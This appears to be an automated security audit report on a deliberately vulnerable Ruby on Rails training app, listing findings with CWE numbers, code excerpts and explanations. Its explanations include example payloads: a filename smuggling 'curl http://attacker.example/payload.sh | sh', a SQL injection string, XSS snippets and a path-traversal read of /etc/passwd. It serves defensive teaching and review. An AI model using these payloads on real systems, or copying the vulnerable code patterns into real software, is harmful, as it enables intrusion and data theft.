
## Dockerfile



No vulnerabilities found.

## app/controllers/admin_controller.rb



## app/controllers/api/v1/mobile_controller.rb



### [CRITICAL] Unsafe constantize allows arbitrary model access
- **File**: `app/controllers/api/v1/mobile_controller.rb:17`
- **CWE**: CWE-470
- **Evidence**:
```
        model = params[:class].classify.constantize
        respond_with model.all.to_json
```
- **Explanation**: An attacker can control `params[:class]` and pass arbitrary class names such as `User`, `AdminUser`, or other sensitive ActiveRecord models. The application resolves the class with `constantize` and then calls `all` (or `find` in `show`), returning the resulting records as JSON. This can expose entire database tables, sensitive user data, secrets, or internal model data without authorization, and can also cause denial of service by dumping very large models.

### [HIGH] Authentication bypass via skipped authenticated filter
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :authenticated
```
- **Explanation**: The controller explicitly disables the application's authentication filter for all actions. Because the actions return model data, an unauthenticated remote attacker can access the endpoints directly. Combined with the user-controlled `params[:class]`, this allows public retrieval of sensitive records that should require an authenticated user.

### [MEDIUM] Spoofable mobile client check
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-290
- **Evidence**:
```
      request.user_agent =~ /ios|android/i
```
- **Explanation**: The only client restriction is based on the `User-Agent` header when no `session[:mobile_param]` is present. An attacker can trivially bypass this check by sending a spoofed `User-Agent` header such as `Android` or `iOS`. If this check is intended to restrict access to mobile clients, it provides no meaningful access control.

## app/controllers/application_controller.rb



### [HIGH] Cross-Site Request Forgery (CSRF) Protection Disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The only CSRF protection call is commented out, so state-changing requests are not protected. An attacker can craft a cross-site form or script that executes as an authenticated user because the browser will send session/auth cookies, allowing unauthorized actions such as data modification, account changes, or other privileged operations.

### [HIGH] Host Header Injection / Mailer URL Poisoning via Global default_url_options
- **File**: `app/controllers/application_controller.rb:14`
- **CWE**: CWE-644
- **Evidence**:
```
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: `request.host_with_port` is derived from the attacker-controlled `Host` header. This code mutates the class-level `ActionMailer::Base.default_url_options`, so generated email links can use an attacker-controlled host. An attacker can poison password reset links, confirmation links, or other token-bearing URLs, causing tokens to be sent to the attacker or users to be redirected to a malicious site. The global mutation also creates a race condition where one request can affect mailer URL generation for other requests.

## app/controllers/benefit_forms_controller.rb



### [CRITICAL] Unsafe Reflection via User-Controlled Constantize
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
file = params[:type].constantize.new(path)
```
- **Explanation**: The attacker fully controls `params[:type]`, which is passed to `constantize` and then instantiated with `.new(path)`. This allows arbitrary Ruby class instantiation, including dangerous classes such as `String`, `File`, `Pathname`, or application models, with attacker-controlled constructor arguments. This can trigger unintended object behavior, enable file access, cause denial of service, or assist further exploitation.

### [CRITICAL] Arbitrary File Read / Path Traversal in send_file
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The attacker can set `params[:type]` to `String` and `params[:name]` to an arbitrary filesystem path, for example `/etc/passwd` or an application secret file. `String.new(path)` produces a path string that is passed directly to `send_file`, causing Rails to stream the requested file back to the attacker. There is no allowlist, filesystem confinement, or authorization check, leading to disclosure of sensitive files, source code, credentials, or configuration data.

## app/controllers/password_resets_controller.rb



### [CRITICAL] Insecure deserialization of untrusted user input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The controller Base64-decodes and `Marshal.load`s an attacker-controlled request parameter. Ruby's `Marshal.load` instantiates arbitrary objects from untrusted data, enabling deserialization gadgets for remote code execution, file access, or bypassing application controls. In this password reset flow, the loaded object is used as the account whose password is updated, directly enabling account takeover.

### [CRITICAL] Broken access control in password reset endpoint
- **File**: `app/controllers/password_resets_controller.rb:3`
- **CWE**: CWE-284
- **Evidence**:
```
  skip_before_action :authenticated

  def reset_password
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

    if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
      user.password = params[:password]
      user.save!
```
- **Explanation**: The password-change action is reachable without authentication and does not validate any password-reset token, nonce, or server-side confirmation state. It trusts an attacker-supplied serialized user object to identify the target account and then saves a new password. An unauthenticated attacker can therefore change another user's password by submitting a crafted `user` parameter, resulting in full account takeover.

### [HIGH] Weak and predictable password reset token
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-640
- **Evidence**:
```
    def generate_token(id, email)
      hash = Digest::MD5.hexdigest(email)
      "#{id}-#{hash}"
    end
```
- **Explanation**: Password reset tokens are derived only from the user id and an MD5 hash of the email address. There is no secret server-side component, no nonce, no expiration, and no single-use enforcement. An attacker who knows or enumerates a user's email can compute the token, pass `confirm_token`, and obtain the password reset form, bypassing the intended email possession requirement. MD5 is also unsuitable for security tokens.

### [HIGH] Reflected XSS in flash message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
        flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: User-controlled `params[:email]` is interpolated into a flash message and marked `html_safe`, disabling Rails' automatic HTML escaping. When the flash is rendered on the next request, injected HTML/JavaScript executes in the victim's session, enabling session theft, CSRF token theft, or account actions performed as the victim.

## app/controllers/pay_controller.rb



### [HIGH] Missing Authorization / IDOR in destroy action
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-862
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The action uses the client-supplied `id` to load and delete a `Pay` record without verifying that the record belongs to `current_user` or that the caller is authorized. An attacker can enumerate or guess `id` values and destroy other users' direct deposit/bank account records, causing unauthorized data deletion and loss of financial configuration.

### [HIGH] Arbitrary decryption endpoint exposing sensitive plaintext
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-327
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: The endpoint decrypts an arbitrary, user-controlled ciphertext and returns the plaintext without binding the request to a specific `Pay` record or checking ownership. If an attacker obtains encrypted sensitive values (for example from logs, backups, or API responses), they can use this endpoint to recover plaintext bank account numbers. It also acts as a decryption oracle, which can aid attacks against weak or unauthenticated encryption modes.

## app/controllers/sessions_controller.rb



### [MEDIUM] Open redirect via user-controlled redirect path
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
```
- **Explanation**: The controller accepts `params[:url]` from the request and later uses it in `redirect_to path` after successful authentication. An attacker can supply an absolute external URL or protocol-relative URL in the `url` parameter, causing the application to redirect the user to an attacker-controlled site. This can be used for phishing, credential theft, or exploiting trust in the application domain.

## app/controllers/tutorials_controller.rb



## app/controllers/users_controller.rb



### [CRITICAL] SQL Injection in User Lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
    user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a SQL string. An attacker can supply a crafted value such as `1' OR '1'='1` or a `UNION SELECT` payload to alter the query. This can expose arbitrary database contents, allow selection of arbitrary user records, and potentially lead to further data modification or privilege escalation.

### [CRITICAL] Mass Assignment via permit!
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
  def user_params
    params.require(:user).permit!
  end
```
- **Explanation**: `permit!` disables Rails strong-parameter protection and permits all submitted attributes. Because `user_params` is used in `create`, an attacker can submit sensitive fields such as `admin`, `role`, `password_digest`, `reset_password_token`, or `id`. This can allow creation of privileged accounts, account takeover, or manipulation of security-critical model attributes.

### [CRITICAL] Broken Access Control / Insecure Direct Object Reference
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
    user = User.where("id = '#{params[:user][:id]}'")[0]

    if user
      user.update(user_params_without_password)
      if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
        user.password = params[:user][:password]
      end
      message = true if user.save!
```
- **Explanation**: The controller loads the user to update from a client-supplied `id` and never verifies that the record belongs to `current_user`. Any authenticated attacker can supply another user's ID and change that user's email and password. If the password change succeeds, the attacker can take over the victim account.

### [HIGH] Privilege Escalation via Permitted admin Attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```
    params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The update parameter sanitizer explicitly permits `admin`, allowing a user to submit `admin=true`. Because `user_params_without_password` is passed to `user.update`, an authenticated attacker can set the `admin` attribute and gain privileged access if that attribute controls authorization.

## app/controllers/work_info_controller.rb



### [HIGH] Broken Access Control / IDOR in Work Info Index
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-862
- **Evidence**:
```
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
```
- **Explanation**: The controller loads a user based solely on the attacker-controlled `params[:user_id]` and renders the `index` action for any non-admin user. It never verifies that the requested `@user` is the currently authenticated user or that the current user is authorized to view that user’s work information. An attacker can enumerate or guess `user_id` values to access other users’ work info, causing unauthorized disclosure of potentially sensitive data.

## app/models/benefits.rb



### [CRITICAL] OS command injection via unsanitized filename in system call
- **File**: `app/models/benefits.rb`:15
- **CWE**: CWE-78
- **Evidence**:
```
      silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is attacker-controlled and is interpolated directly into a shell command executed with `system`. A filename containing shell metacharacters, such as `foo; curl http://attacker.example/payload.sh | sh`, will be executed by the shell, allowing remote code execution on the server.

### [HIGH] Path traversal / arbitrary file write via user-controlled filename
- **File**: `app/models/benefits.rb`:6
- **CWE**: CWE-22
- **Evidence**:
```
    full_file_name = "#{data_path}/#{file.original_filename}"
    f = File.open(full_file_name, "wb+")
    f.write file.read
```
- **Explanation**: The uploaded file name is used directly to build the destination path under `public/data`. If the filename contains path traversal sequences such as `../../config/secrets.yml` or an absolute path, the application can write the uploaded contents outside the intended directory. This may allow overwriting application files, configuration files, or placing attacker-controlled files in publicly accessible locations.

## app/models/user.rb



### [HIGH] Weak password hashing with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: User passwords are stored using unsalted MD5. MD5 is cryptographically broken and extremely fast, allowing attackers who obtain the password hashes to crack them offline using rainbow tables or brute force. This can lead to credential reuse and account takeover.

### [MEDIUM] Password validation only enforced on create
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-521
- **Evidence**:
```
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
                       on: :create,
                       if: :password
```
- **Explanation**: Password presence, confirmation, and length validations are limited to `:create`. Any password update path that assigns and saves `password` bypasses these checks, while `hash_password` still hashes the new value. An attacker able to update a password could set an empty or very short password and authenticate to the account.

### [MEDIUM] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
      return auth
    end
```
- **Explanation**: The authentication flow returns different error messages for unknown emails versus incorrect passwords. An attacker can submit candidate emails and observe the response to enumerate valid accounts, enabling targeted credential stuffing, phishing, or further attacks.

### [LOW] ReDoS in email validation regex
- **File**: `app/models/user.rb:13`
- **CWE**: CWE-1333
- **Evidence**:
```
  validates_format_of :email, with: /.+@.+\..+/i
```
- **Explanation**: The email validation regex contains multiple greedy, unanchored quantifiers. A crafted long email string can cause excessive backtracking during validation, consuming CPU and potentially causing denial of service.

## app/models/work_info.rb



### [HIGH] Cleartext storage of SSN due to disabled encryption callback
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The model defines `encrypt_ssn`, but the encryption callback is commented out and never invoked. If `SSN` is assigned and the record is saved, the SSN can be persisted in cleartext in the database. Anyone with database access, backups, logs, or a data-exfiltration path can obtain sensitive SSN data.

### [HIGH] Unauthenticated AES-CBC encryption/decryption enabling integrity attacks and padding oracles
- **File**: `app/models/work_info.rb:22`
- **CWE**: CWE-327
- **Evidence**:
```
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: The model uses `aes-256-cbc` without any MAC or authenticated encryption mode. CBC mode provides confidentiality but no integrity. An attacker who can modify `encrypted_ssn` can cause tampering or trigger padding errors. If those errors are observable through application responses, logs, or timing, this can become a padding oracle attack allowing plaintext recovery of the SSN. Use AES-GCM or encrypt-then-MAC with a strong authenticated mode.

### [MEDIUM] Reused/predictable CBC IV per user
- **File**: `app/models/work_info.rb:34`
- **CWE**: CWE-329
- **Evidence**:
```
    def iv
      raise "No IV for this User" unless self.key_management.try(:iv).present?
      self.key_management.iv
    end
```
- **Explanation**: The IV is fetched from a per-user `key_management` record and reused for encryption/decryption with the same key. CBC mode requires a fresh, unpredictable IV for every encryption operation. Reusing an IV with the same key leaks equality patterns and can allow correlation of ciphertexts; if the IV is predictable, attackers may be able to test candidate plaintexts or infer relationships between encrypted SSNs. Generate a random IV per encryption and store it alongside the ciphertext.

## app/views/layouts/shared/_header.html.erb



### [HIGH] Stored Cross-Site Scripting (XSS) via html_safe
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
                  <span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (for example from registration or profile updates). Calling `html_safe` disables Rails' automatic HTML escaping, so any HTML or JavaScript stored in the name is rendered raw in the authenticated header. An attacker who controls the name can inject a payload such as `<img src=x onerror=...>` or `<script>...</script>`, which executes in the browser context of the user viewing the header. This can lead to session cookie theft, CSRF token theft, malicious actions performed as the victim, or UI defacement.

## app/views/sessions/new.html.erb



### [HIGH] DOM-based XSS via URL hash
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
```
- **Explanation**: The page reads an attacker-controlled value from `location.hash`, decodes it, and writes it directly into the DOM with `document.write` without sanitization or escaping. An attacker can craft a URL such as `https://example.com/login#x=<img src=x onerror=alert(1)>`; when the victim visits it, the payload is injected into the page and executed in the victim's browser. This can lead to session hijacking, credential theft, phishing, or other client-side compromise.

## config/initializers/constants.rb



### [HIGH] Hardcoded cryptographic secret used as access token salt
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The access token salt is hardcoded in source code and will likely be exposed in version control, backups, or logs. If this salt participates in token generation or validation, an attacker with access to the source can forge, replay, or predict tokens, leading to authentication bypass or session hijacking.

### [HIGH] Hardcoded cryptographic secret used as initialization vector
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-798
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The initialization vector is hardcoded in source code. If this value is used for encryption, exposure allows an attacker to decrypt protected data or predict ciphertext structure. Hardcoded IVs also weaken encryption by removing randomness and can enable chosen-plaintext or related-key attacks depending on the cipher mode.

## config/initializers/key.rb



### [HIGH] Hardcoded Cryptographic Key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The application embeds a static key directly in source code. If this key is used for encryption, signing, token generation, or session protection, an attacker who obtains the source code can decrypt protected data, forge signed values, or bypass authentication/session controls. The key is also predictable and cannot be rotated without redeploying code.

## config/initializers/session_store.rb



### [MEDIUM] Session Cookie Without HttpOnly Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The Rails session cookie is explicitly configured with `httponly: false`, allowing JavaScript running in the browser to access the session cookie. If the application contains any XSS vulnerability, an attacker can read `_railsgoat_session` and steal the victim's session, leading to account takeover or unauthorized actions as the victim.

## openshift-configs/Dockerfile



### [HIGH] Use of end-of-life Ruby base image
- **File**: `openshift-configs/Dockerfile`:1
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is end-of-life and no longer receives security patches. Applications built from this base image inherit known unpatched Ruby and system-library CVEs. An attacker can exploit vulnerable Ruby standard-library behavior, such as URI parsing, REXML handling, or regex processing, to cause denial of service, information disclosure, or potentially remote code execution.

### [MEDIUM] Entire build context copied into image
- **File**: `openshift-configs/Dockerfile`:8
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: The Dockerfile copies the entire build context into the image. If a `.dockerignore` file is absent or incomplete, sensitive files such as `.env`, `.git`, credentials, private keys, certificates, or developer artifacts can be baked into the image. Anyone able to pull or inspect the image can extract those files, leading to credential exposure or source-code disclosure.

### [LOW] Group-writable application directory
- **File**: `openshift-configs/Dockerfile`:9
- **CWE**: CWE-276
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The application tree is made writable by group `0`. On OpenShift, containers commonly run with arbitrary UIDs but group `0`, so any process inside the container can modify application code and configuration files. This enables persistence and tampering after a limited compromise, for example by replacing Ruby files that the application later executes.
